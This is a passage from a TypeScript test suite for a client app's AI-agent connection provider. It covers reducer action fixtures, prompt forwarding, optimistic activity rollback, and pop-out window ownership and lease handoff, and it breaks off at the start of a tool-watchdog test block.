      name: "USAGE_UPDATE",
      action: {
        type: "USAGE_UPDATE",
        contextKey: "k1",
        usage: { used: 1, size: 10 },
        boundaryAt: 1,
      },
    },
    {
      name: "SESSION_STARTED",
      action: {
        type: "SESSION_STARTED",
        contextKey: "k1",
        sessionId: "new-sess",
      },
    },
    {
      name: "SESSION_MODES",
      action: {
        type: "SESSION_MODES",
        contextKey: "k1",
        modes: {
          current_mode_id: "plan",
          available_modes: [{ id: "plan", name: "Plan", description: null }],
        },
      },
    },
    {
      name: "SESSION_CONFIG_OPTIONS",
      action: {
        type: "SESSION_CONFIG_OPTIONS",
        contextKey: "k1",
        configOptions: [
          {
            id: "model",
            name: "Model",
            description: null,
            category: null,
            kind: {
              type: "select",
              current_value: "m1",
              options: [{ value: "m1", name: "M1" }],
              groups: [],
            },
          },
        ],
      },
    },
    {
      name: "CONFIG_STALE_CHANGED",
      action: {
        type: "CONFIG_STALE_CHANGED",
        contextKey: "k1",
        stale: true,
        kind: "agent_config",
      },
    },
    {
      name: "SELECTORS_READY",
      action: { type: "SELECTORS_READY", contextKey: "k1" },
    },
    {
      name: "PROMPT_CAPABILITIES",
      action: {
        type: "PROMPT_CAPABILITIES",
        contextKey: "k1",
        promptCapabilities: {
          image: true,
          audio: false,
          embedded_context: true,
        },
      },
    },
    {
      name: "FORK_SUPPORTED",
      action: {
        type: "FORK_SUPPORTED",
        contextKey: "k1",
        supported: true,
      },
    },
    {
      name: "MODE_CHANGED",
      action: {
        type: "MODE_CHANGED",
        contextKey: "k1",
        modeId: "plan",
      },
      conn: {
        modes: {
          current_mode_id: "default",
          available_modes: [
            { id: "default", name: "Default", description: null },
            { id: "plan", name: "Plan", description: null },
          ],
        },
      },
    },
    {
      name: "PLAN_UPDATE",
      action: {
        type: "PLAN_UPDATE",
        contextKey: "k1",
        entries: [{ content: "a", status: "pending", priority: "medium" }],
        receivedAt: 1,
      },
    },
    {
      name: "TURN_ATTEMPT_ROLLBACK",
      action: { type: "TURN_ATTEMPT_ROLLBACK", contextKey: "k1" },
    },
    {
      name: "CLAUDE_API_RETRY",
      action: {
        type: "CLAUDE_API_RETRY",
        contextKey: "k1",
        retry: {
          sessionId: "s1",
          attempt: 1,
          maxRetries: 3,
          error: "rate limit",
          errorStatus: 429,
          retryDelayMs: 1000,
          reportsError: true,
        },
      },
    },
    {
      name: "ASYNC_TASK",
      action: {
        type: "ASYNC_TASK",
        contextKey: "k1",
        delta: {
          task_id: "task-1",
          spawned: true,
          name: "pnpm test",
        },
      },
    },
    {
      name: "TOOL_CALL",
      action: {
        type: "TOOL_CALL",
        contextKey: "k1",
        tool_call_id: "t1",
        title: "Bash",
        kind: "execute",
        status: "pending",
        content: null,
        raw_input: "{}",
        raw_output: null,
        locations: null,
        meta: null,
        images: null,
        receivedAt: 1,
      },
    },
    {
      name: "TOOL_CALL_UPDATE",
      action: {
        type: "TOOL_CALL_UPDATE",
        contextKey: "k1",
        tool_call_id: "t1",
        title: "Bash",
        fallback_title: "tool",
        fallback_kind: "tool",
        status: "in_progress",
        content: null,
        raw_input: null,
        raw_output: "out",
        raw_output_append: true,
        locations: null,
        meta: null,
        images: null,
        receivedAt: 1,
      },
    },
    {
      name: "PERMISSION_REQUEST",
      action: {
        type: "PERMISSION_REQUEST",
        contextKey: "k1",
        request_id: "req-1",
        tool_call: { toolCallId: "t1" },
        fallback_title: "tool",
        fallback_kind: "tool",
        options: [],
      },
    },
    {
      name: "PERMISSION_CLEARED",
      action: {
        type: "PERMISSION_CLEARED",
        contextKey: "k1",
        requestId: "req-0",
      },
    },
    {
      name: "SET_ASK_QUESTION",
      action: {
        type: "SET_ASK_QUESTION",
        contextKey: "k1",
        pendingAskQuestion: {
          question_id: "q1",
          questions: [
            {
              id: "q1",
              question: "?",
              header: "H",
              multi_select: false,
              options: [],
            },
          ],
          created_at: "2020-01-01T00:00:00.000Z",
        },
      },
    },
    {
      name: "CLEAR_ASK_QUESTION",
      action: {
        type: "CLEAR_ASK_QUESTION",
        contextKey: "k1",
        questionId: "ask-0",
      },
    },
    {
      name: "SET_PLAN_APPROVAL",
      action: {
        type: "SET_PLAN_APPROVAL",
        contextKey: "k1",
        pendingPlanApproval: {
          approval_id: "approval-1",
          tool_call_id: "plan-tool-1",
          plan_markdown: "new plan",
          created_at: "2020-01-02T00:00:00.000Z",
        },
      },
    },
    {
      name: "CLEAR_PLAN_APPROVAL",
      action: {
        type: "CLEAR_PLAN_APPROVAL",
        contextKey: "k1",
        approvalId: "approval-0",
      },
    },
    {
      name: "SET_PENDING_QUESTION",
      action: {
        type: "SET_PENDING_QUESTION",
        contextKey: "k1",
        pendingQuestion: {
          tool_call_id: "tq2",
          question: "continue?",
        },
      },
    },
    {
      name: "SET_BACKGROUND_OUTSTANDING",
      action: {
        type: "SET_BACKGROUND_OUTSTANDING",
        contextKey: "k1",
        outstanding: 2,
        outOfTurnSettleCount: 0,
        turnsCount: 0,
        tasks: [],
      },
    },
    {
      name: "AVAILABLE_COMMANDS",
      action: {
        type: "AVAILABLE_COMMANDS",
        contextKey: "k1",
        commands: [{ name: "help", description: "Help" }],
      },
    },
    {
      name: "ACP_LOAD_ERROR",
      action: {
        type: "ACP_LOAD_ERROR",
        contextKey: "k1",
        message: "gone",
        code: "resource_not_found",
      },
    },
  ]

  it("documents the closed frame-path FrameAction set", () => {
    const types = framePathFixtures.map((f) => f.action.type).sort()
    expect(types).toEqual(
      [
        "ACP_LOAD_ERROR",
        "ASYNC_TASK",
        "AVAILABLE_COMMANDS",
        "CLAUDE_API_RETRY",
        "CLEAR_ASK_QUESTION",
        "CLEAR_PLAN_APPROVAL",
        "CONFIG_STALE_CHANGED",
        "CONTENT_DELTA",
        "CONTINUATION_WAITING_CHANGED",
        "ERROR",
        "FORK_SUPPORTED",
        "MODE_CHANGED",
        "PERMISSION_CLEARED",
        "PERMISSION_REQUEST",
        "PLAN_UPDATE",
        "PROMPT_CAPABILITIES",
        "SELECTORS_READY",
        "SESSION_CONFIG_OPTIONS",
        "SESSION_MODES",
        "SESSION_STARTED",
        "SET_ASK_QUESTION",
        "SET_BACKGROUND_OUTSTANDING",
        "SET_PLAN_APPROVAL",
        "SET_PENDING_QUESTION",
        "STATUS_CHANGED",
        "THINKING",
        "TURN_ATTEMPT_ROLLBACK",
        "TOOL_CALL",
        "TOOL_CALL_UPDATE",
        "USAGE_UPDATE",
      ].sort()
    )
  })

  it.each(framePathFixtures)(
    "single-action and one-item frame match for $name",
    ({ action, conn }) => {
      const state = new Map([["k1", baseConn(conn)]])
      __resetWritableConnectionsCloneCount()
      const single = __connectionsReducerForTests(state, action)
      __resetWritableConnectionsCloneCount()
      const framed = __connectionsReducerForTests(state, {
        type: "APPLY_EVENT_FRAME",
        frames: [
          {
            contextKey: "k1",
            deliveryIds: [1],
            actions: [action],
            highestSeq: 0,
          },
        ],
      })
      // Frame path clones the outer map exactly once.
      expect(__getWritableConnectionsCloneCount()).toBe(1)
      expect(framed.get("k1")).toEqual(single.get("k1"))
    }
  )
})

describe("request usage generation clock", () => {
  async function connectPromptingOwner() {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 2)
    })
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    return handlers
  }

  it("keeps tool-call-only usage by starting the clock on top-level tool output", async () => {
    const handlers = await connectPromptingOwner()

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      received_at: 1_000,
      type: "tool_call",
      tool_call_id: "tool-1",
      title: "Read",
      kind: "read",
      status: "in_progress",
      content: null,
      raw_input: null,
      raw_output: null,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      received_at: 1_750,
      type: "request_usage",
      output_tokens: 25,
      duration_ms: null,
    })

    expect(h.store!.getConnection(TAB)?.requestUsage).toMatchObject({
      outputTokens: 25,
      generationMs: 750,
      sampleCount: 1,
    })
  })

  it("does not start the clock for a status-only tool call update", async () => {
    const handlers = await connectPromptingOwner()

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      received_at: 1_000,
      type: "tool_call_update",
      tool_call_id: "tool-1",
      title: null,
      status: "completed",
      content: null,
      raw_input: null,
      raw_output: null,
    })

    expect(h.store!.getConnection(TAB)?.generationClockStartedAt).toBeNull()
  })
})

describe("send_prompt_forwards_prompt_context_to_api", () => {
  it("forwards promptContext as the required sixth argument to acpPrompt", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    await act(async () => {
      await h.actions!.sendPrompt(TAB, [{ type: "text", text: "wire" }], {
        folderId: 1,
        conversationId: 2,
        clientMessageId: "m1",
        promptContext: {
          visibleText: "README.md task",
          locale: "zh_cn",
        },
      })
    })

    expect(acpPromptMock).toHaveBeenCalledWith(
      "spawned-conn",
      [{ type: "text", text: "wire" }],
      1,
      2,
      "m1",
      {
        visibleText: "README.md task",
        locale: "zh_cn",
      },
      undefined,
      null
    )
  })

  it("supplies null context when an older direct caller omits promptContext", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    await act(async () => {
      await h.actions!.sendPrompt(TAB, [{ type: "text", text: "wire" }], {
        folderId: 1,
        conversationId: 2,
        clientMessageId: "m1",
      })
    })

    expect(acpPromptMock).toHaveBeenCalledWith(
      "spawned-conn",
      [{ type: "text", text: "wire" }],
      1,
      2,
      "m1",
      {
        visibleText: null,
        locale: null,
      },
      undefined,
      null
    )
  })
})

describe("root_conversation_activity_at_acp_dispatch_boundaries", () => {
  it("begins root activity immediately before acpPrompt and keeps it on success", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 2)
    })
    expect(useAppWorkspaceStore.getState().optimisticActivityById.has(2)).toBe(
      false
    )

    await act(async () => {
      await h.actions!.sendPrompt(TAB, [{ type: "text", text: "wire" }])
    })

    expect(acpPromptMock).toHaveBeenCalledTimes(1)
    expect(useAppWorkspaceStore.getState().optimisticActivityById.has(2)).toBe(
      true
    )
  })

  it("rolls back the exact prompt token when acpPrompt rejects", async () => {
    acpPromptMock.mockRejectedValueOnce(new Error("send failed"))
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 2)
    })

    await expect(
      h.actions!.sendPrompt(TAB, [{ type: "text", text: "wire" }])
    ).rejects.toThrow("send failed")
    expect(useAppWorkspaceStore.getState().optimisticActivityById.has(2)).toBe(
      false
    )
  })

  it("rolls back exact overlay and rethrows TurnBusyError for busy/TurnInProgress", async () => {
    const { TurnBusyError } = await import("@/lib/turn-busy")
    acpPromptMock.mockRejectedValueOnce(new TurnBusyError())
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 2)
    })

    // Activity begins immediately before the wire call; busy rejection must
    // roll the exact overlay back and propagate the same TurnBusyError so the
    // lifecycle/requeue path can catch it.
    await expect(
      h.actions!.sendPrompt(TAB, [{ type: "text", text: "wire" }])
    ).rejects.toBeInstanceOf(TurnBusyError)
    expect(useAppWorkspaceStore.getState().optimisticActivityById.has(2)).toBe(
      false
    )
    expect(acpPromptMock).toHaveBeenCalledTimes(1)
  })

  it("uses explicit opts.conversationId over the bound connection id", async () => {
    useAppWorkspaceStore
      .getState()
      .applyConversationUpsert(makeSummary({ id: 3 }))
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 2)
    })

    await act(async () => {
      await h.actions!.sendPrompt(TAB, [{ type: "text", text: "wire" }], {
        conversationId: 3,
      })
    })

    const optimistic = useAppWorkspaceStore.getState().optimisticActivityById
    expect(optimistic.has(3)).toBe(true)
    expect(optimistic.has(2)).toBe(false)
  })

  it("rejects a connection-not-found error for an unknown connection context", async () => {
    await mountProvider()

    await expect(
      h.actions!.sendPrompt("missing-key", [{ type: "text", text: "wire" }])
    ).rejects.toMatchObject({
      code: "connection_not_found",
      message: expect.stringContaining("missing-key"),
    })

    expect(acpPromptMock).not.toHaveBeenCalled()
    expect(useAppWorkspaceStore.getState().optimisticActivityById.size).toBe(0)
  })

  it("begins viewer root activity through the connection-bound id", async () => {
    h.acpFindConnectionForConversation.mockResolvedValueOnce({
      connection_id: "owner-conn",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 2)
    })

    await act(async () => {
      await h.actions!.sendPrompt(TAB, [{ type: "text", text: "viewer send" }])
    })

    expect(useAppWorkspaceStore.getState().optimisticActivityById.has(2)).toBe(
      true
    )
  })

  it("begins root activity immediately before acpAnswerQuestion and keeps it on success", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 2)
    })
    expect(useAppWorkspaceStore.getState().optimisticActivityById.has(2)).toBe(
      false
    )

    await act(async () => {
      await h.actions!.answerQuestion(TAB, "q-1", {
        answers: [{ questionId: "choice", labels: ["A"] }],
        declined: false,
      })
    })

    expect(acpAnswerQuestionMock).toHaveBeenCalledTimes(1)
    expect(useAppWorkspaceStore.getState().optimisticActivityById.has(2)).toBe(
      true
    )
  })

  it("rolls back the exact answer-question token when acpAnswerQuestion rejects", async () => {
    acpAnswerQuestionMock.mockRejectedValueOnce(new Error("answer failed"))
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 2)
    })

    await expect(
      h.actions!.answerQuestion(TAB, "q-1", {
        answers: [{ questionId: "choice", labels: ["A"] }],
        declined: false,
      })
    ).rejects.toThrow("answer failed")
    expect(useAppWorkspaceStore.getState().optimisticActivityById.has(2)).toBe(
      false
    )
  })

  it("does not begin root activity for delegation-child answerQuestion", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 2)
    })

    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: "child-1",
        parentConnectionId: "spawned-conn",
        parentToolUseId: "tool-1",
        agentType: "codex",
      })
    })

    await act(async () => {
      await h.actions!.answerQuestion("child-1", "q-child", {
        answers: [{ questionId: "choice", labels: ["A"] }],
        declined: false,
      })
    })

    expect(acpAnswerQuestionMock).toHaveBeenCalledTimes(1)
    expect(useAppWorkspaceStore.getState().optimisticActivityById.size).toBe(0)
  })
})

describe("AcpConnectionsProvider pop-out ownership bridge", () => {
  it("releaseConnectionWithoutDisconnect removes main owner without acpDisconnect", async () => {
    const {
      releaseConnectionWithoutDisconnect,
      __resetTransferFencesForTests,
    } = await import("@/lib/conversation-popout-acp-bridge")
    __resetTransferFencesForTests()

    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("spawned-conn")
    expect(h.store!.getConnection(TAB)?.isViewer).toBe(false)

    h.acpDisconnect.mockClear()
    await act(async () => {
      await releaseConnectionWithoutDisconnect(42, "op-release")
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("releaseWebOwnerAttach releases a shared lease without killing the agent", async () => {
    const { releaseWebOwnerAttach, __resetTransferFencesForTests } =
      await import("@/lib/conversation-popout-acp-bridge")
    __resetTransferFencesForTests()
    h.isDesktop = false
    h.acpConnectOrAttach.mockResolvedValue(sharedResponse())
    h.acpReleaseLease.mockResolvedValue(undefined)

    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.store!.getConnection(TAB)?.sharedSession).toMatchObject({
      generation: 1,
      leaseId: "lease-1",
    })

    h.acpDisconnect.mockClear()
    h.acpTerminateSharedSession.mockClear()
    h.acpReleaseLease.mockClear()
    await act(async () => {
      await releaseWebOwnerAttach(42)
    })

    expect(h.acpReleaseLease).toHaveBeenCalledWith("conn", 1, "lease-1")
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.acpTerminateSharedSession).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("claimConnectionOwnership attaches as owner without spawning a second agent", async () => {
    const { claimConnectionOwnership, __resetTransferFencesForTests } =
      await import("@/lib/conversation-popout-acp-bridge")
    __resetTransferFencesForTests()

    await mountProvider()
    h.acpConnect.mockClear()
    h.attach.mockClear()

    const detachedKey = "conversation-99-claude_code"
    await act(async () => {
      const result = await claimConnectionOwnership({
        conversationId: 99,
        connectionId: "live-rebind-conn",
        agentType: "claude_code",
        workingDir: "/tmp/repo",
        operationId: "op-claim",
        contextKey: detachedKey,
        ownershipGeneration: 2,
        ownerWindowLabel: "conversation-99",
      })
      expect(result.connectionId).toBe("live-rebind-conn")
      expect(result.ownershipGeneration).toBe(2)
    })

    expect(h.acpConnect).not.toHaveBeenCalled()
    const claimed = h.store!.getConnection(detachedKey)
    expect(claimed).toBeTruthy()
    expect(claimed!.connectionId).toBe("live-rebind-conn")
    expect(claimed!.isViewer).toBe(false)
    expect(claimed!.conversationId).toBe(99)
    expect(claimed!.ownershipGeneration).toBe(2)
    expect(claimed!.ownerOperationId).toBe("op-claim")
    // Web/attach path: ownership claim attaches the existing connection.
    expect(h.attach).toHaveBeenCalledWith(
      "live-rebind-conn",
      expect.anything(),
      expect.anything()
    )
  })

  it("two sequential reverse reclaims adopt post-reverse lease so tab close disconnects", async () => {
    const {
      releaseConnectionWithoutDisconnect,
      reclaimAfterAbort,
      __resetTransferFencesForTests,
    } = await import("@/lib/conversation-popout-acp-bridge")
    __resetTransferFencesForTests()

    h.acpFindConnectionForConversation.mockResolvedValue(null)
    // Reclaim requires liveness via snapshot before CONNECTION_CREATED.
    h.acpGetSessionSnapshot.mockResolvedValue({
      connection_id: "spawned-conn",
      status: "connected",
    })
    h.denormalizeSnapshot.mockReturnValue({
      connectionId: "spawned-conn",
      status: "connected",
      sessionId: null,
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingAskQuestion: null,
      pendingUserMessage: null,
      promptCapabilities: null,
      selectorsReady: false,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      lastError: null,
      eventSeq: 0,
      activeDelegations: [],
      toolWatchdogProjections: {},
      delegationRoute: null,
    })
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    h.acpDisconnect.mockClear()

    // First failed live handoff: reverse stamps main/op-A/gen=2.
    await act(async () => {
      await releaseConnectionWithoutDisconnect(42, "op-A")
    })
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    await act(async () => {
      await reclaimAfterAbort(42, "op-A", {
        ownershipGeneration: 2,
        ownerWindowLabel: "main",
      })
    })
    let conn = h.store!.getConnection(TAB)
    expect(conn).toBeTruthy()
    expect(conn!.ownerOperationId).toBe("op-A")
    expect(conn!.ownershipGeneration).toBe(2)
    expect(conn!.ownerWindowLabel).toBe("main")
    expect(h.acpConnect).toHaveBeenCalledTimes(1)

    // Second failed live handoff: reverse stamps main/op-B/gen=4.
    // Reclaim must NOT restore the pre-transfer snapshot (op-A/gen=2).
    await act(async () => {
      await releaseConnectionWithoutDisconnect(42, "op-B")
    })
    await act(async () => {
      await reclaimAfterAbort(42, "op-B", {
        ownershipGeneration: 4,
        ownerWindowLabel: "main",
      })
    })
    conn = h.store!.getConnection(TAB)
    expect(conn).toBeTruthy()
    expect(conn!.ownerOperationId).toBe("op-B")
    expect(conn!.ownershipGeneration).toBe(4)
    expect(conn!.ownerWindowLabel).toBe("main")
    expect(h.acpConnect).toHaveBeenCalledTimes(1)

    // Closing the restored main tab must disconnect with the live lease.
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", {
      expectedOwnerWindow: "main",
      expectedOperationId: "op-B",
      expectedOwnershipGeneration: 4,
      origin: "explicit_user",
    })
  })

  it("reclaimAfterAbort throws connection_gone when snapshot is null (no dead owner)", async () => {
    const {
      releaseConnectionWithoutDisconnect,
      reclaimAfterAbort,
      __resetTransferFencesForTests,
    } = await import("@/lib/conversation-popout-acp-bridge")
    __resetTransferFencesForTests()

    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    await act(async () => {
      await releaseConnectionWithoutDisconnect(42, "op-gone")
    })
    expect(h.store!.getConnection(TAB)).toBeUndefined()

    // Reverse succeeded but agent exited before reclaim proves liveness.
    h.acpGetSessionSnapshot.mockResolvedValue(null)

    await expect(
      act(async () => {
        await reclaimAfterAbort(42, "op-gone", {
          ownershipGeneration: 3,
          ownerWindowLabel: "main",
        })
      })
    ).rejects.toThrow(/connection_gone/i)

    // Must not invent a connecting/dead owner that blocks later connect.
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("pre-ready reverse refreshes lease in place without inventing CONNECTION_CREATED", async () => {
    const { reclaimAfterAbort, __resetTransferFencesForTests } =
      await import("@/lib/conversation-popout-acp-bridge")
    __resetTransferFencesForTests()

    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    const before = h.store!.getConnection(TAB)
    expect(before).toBeTruthy()
    // Stale lease from a prior incarnation (op-A/gen-2) while main still holds.
    // Simulate by reclaiming once with that lease first via release+reclaim,
    // then refresh without a second release (pre-ready path).
    await act(async () => {
      await reclaimAfterAbort(42, "op-B", {
        ownershipGeneration: 4,
        ownerWindowLabel: "main",
      })
    })
    const conn = h.store!.getConnection(TAB)
    expect(conn).toBeTruthy()
    expect(conn!.connectionId).toBe("spawned-conn")
    expect(conn!.ownerOperationId).toBe("op-B")
    expect(conn!.ownershipGeneration).toBe(4)
    expect(conn!.ownerWindowLabel).toBe("main")
    // No second spawn / invent — still the live connection.
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.store!.getConnection(TAB)?.status).not.toBeUndefined()
  })

  it("fenced disconnect snapshots for reclaim; late reverse restores main owner", async () => {
    // R7 Critical barrier: null-closed wait + source-tab unmount drops local
    // entry but snapshots into releasedForReclaim → late Reversed full reclaim
    // restores main owner (not in-place no-op on empty map).
    const {
      markTransferringOut,
      getTransferFence,
      reclaimAfterAbort,
      __resetTransferFencesForTests,
    } = await import("@/lib/conversation-popout-acp-bridge")
    __resetTransferFencesForTests()

    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpGetSessionSnapshot.mockResolvedValue({
      connection_id: "spawned-conn",
      status: "connected",
    })
    h.denormalizeSnapshot.mockReturnValue({
      connectionId: "spawned-conn",
      status: "connected",
      sessionId: null,
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingAskQuestion: null,
      pendingUserMessage: null,
      promptCapabilities: null,
      selectorsReady: false,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      lastError: null,
      eventSeq: 0,
      activeDelegations: [],
      toolWatchdogProjections: {},
      delegationRoute: null,
    })
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("spawned-conn")

    markTransferringOut(42, "op-fenced-teardown")
    h.acpDisconnect.mockClear()

    // Source main tab unmount while transfer fence is set (reverse pending).
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(getTransferFence(42)?.mainReleased).toBe(true)
    expect(getTransferFence(42)?.operationId).toBe("op-fenced-teardown")

    // Late reverse: full reclaim from releasedForReclaim snapshot.
    await act(async () => {
      await reclaimAfterAbort(42, "op-fenced-teardown", {
        ownershipGeneration: 11,
        ownerWindowLabel: "main",
      })
    })

    const restored = h.store!.getConnection(TAB)
    expect(restored).toBeTruthy()
    expect(restored!.connectionId).toBe("spawned-conn")
    expect(restored!.ownerOperationId).toBe("op-fenced-teardown")
    expect(restored!.ownershipGeneration).toBe(11)
    expect(restored!.ownerWindowLabel).toBe("main")
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
  })

  it("reclaimAfterAbort fails closed when map empty and no released snapshot", async () => {
    const { reclaimAfterAbort, __resetTransferFencesForTests } =
      await import("@/lib/conversation-popout-acp-bridge")
    __resetTransferFencesForTests()

    await mountProvider()
    // No connect / no release snapshot — reverse lease cannot be adopted.
    await expect(
      act(async () => {
        await reclaimAfterAbort(42, "op-orphan", {
          ownershipGeneration: 9,
          ownerWindowLabel: "main",
        })
      })
    ).rejects.toThrow(/reclaim_failed|releasedForReclaim/i)
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("suppressed owner disconnect never acpDisconnects (post-ack detached lifetime)", async () => {
    const {
      setSuppressFrontendDisconnect,
      isFrontendDisconnectSuppressed,
      __resetTransferFencesForTests,
    } = await import("@/lib/conversation-popout-acp-bridge")
    const {
      resolveDetachedConnectGate,
      shouldClearSuppressOnDetachedCommitAck,
    } = await import("@/lib/conversation-popout-detached-bootstrap")
    __resetTransferFencesForTests()

    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("spawned-conn")
    expect(h.store!.getConnection(TAB)?.isViewer).toBe(false)

    // Detached bootstrap: suppress for full window lifetime (pre-ack).
    setSuppressFrontendDisconnect(42, true)
    expect(isFrontendDisconnectSuppressed(42)).toBe(true)

    // Spec 17 / applyAck: commit-ack must not clear suppress. Page only sets
    // commitAcked; gate still reports suppress true; bridge flag stays set.
    expect(shouldClearSuppressOnDetachedCommitAck()).toBe(false)
    expect(
      resolveDetachedConnectGate({
        bootstrapReady: true,
        isLivePath: true,
        commitAcked: true,
      }).suppressFrontendDisconnect
    ).toBe(true)
    // Simulated applyAck never calls setSuppress(..., false).
    expect(isFrontendDisconnectSuppressed(42)).toBe(true)

    h.acpDisconnect.mockClear()

    // Wire through the real disconnect path used by useConnectionLifecycle
    // unmount (shouldDisconnectOnUnmount → connDisconnect → provider.disconnect).
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })

    expect(h.acpDisconnect).toHaveBeenCalledTimes(0)
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    // Suppress flag survives disconnect (dies only with JS context / explicit clear).
    expect(isFrontendDisconnectSuppressed(42)).toBe(true)
  })

  it("suppressed owner with pending_permission never acpDisconnects", async () => {
    const {
      setSuppressFrontendDisconnect,
      isFrontendDisconnectSuppressed,
      __resetTransferFencesForTests,
    } = await import("@/lib/conversation-popout-acp-bridge")
    __resetTransferFencesForTests()

    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })

    // Kill vector: status=connected + real pending_permission + 0 background.
    // shouldDisconnectOnUnmount does NOT check pendingPermission, so unmount
    // would call disconnect() — suppress must short-circuit before acpDisconnect.
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-detached-perm",
      tool_call: {
        kind: "execute",
        status: "pending",
        toolCallId: "call-detached-perm",
      },
      options: [],
    })

    const conn = h.store!.getConnection(TAB)
    expect(conn?.conversationId).toBe(42)
    expect(conn?.isViewer).toBe(false)
    expect(conn?.status).toBe("connected")
    expect(conn?.backgroundOutstanding).toBe(0)
    expect(conn?.pendingPermission).not.toBeNull()
    expect(conn?.pendingPermission?.request_id).toBe("req-detached-perm")

    setSuppressFrontendDisconnect(42, true)
    expect(isFrontendDisconnectSuppressed(42)).toBe(true)
    h.acpDisconnect.mockClear()

    // Unmount/teardown path with a live permission prompt still open.
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })

    expect(h.acpDisconnect).toHaveBeenCalledTimes(0)
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(isFrontendDisconnectSuppressed(42)).toBe(true)
  })
})

describe("tool_watchdog_changed reduction and desktop notification", () => {
  beforeEach(async () => {
    const { __resetToolWatchdogNotifyDedupeForTests } =
      await import("@/contexts/acp-connections-context")
    __resetToolWatchdogNotifyDedupeForTests()
    h.isDesktop = true
    Object.defineProperty(document, "hidden", {
      configurable: true,
      get: () => true,
    })
  })

  function projection(
    overrides: Partial<import("@/lib/types").ToolWatchdogProjection> = {}
  ): import("@/lib/types").ToolWatchdogProjection {
    return {
      lease_id: "lease-w1",
      version: 2,
      tool_title: "terminal",
      phase: "grace",
      last_progress_at: "2026-07-23T00:00:00.000Z",
      transition_at: "2026-07-23T00:00:00.000Z",
      grace_deadline: "2026-07-23T00:10:00.000Z",
      cancellation_scope: null,
      error_code: null,
      ...overrides,
    }
  }

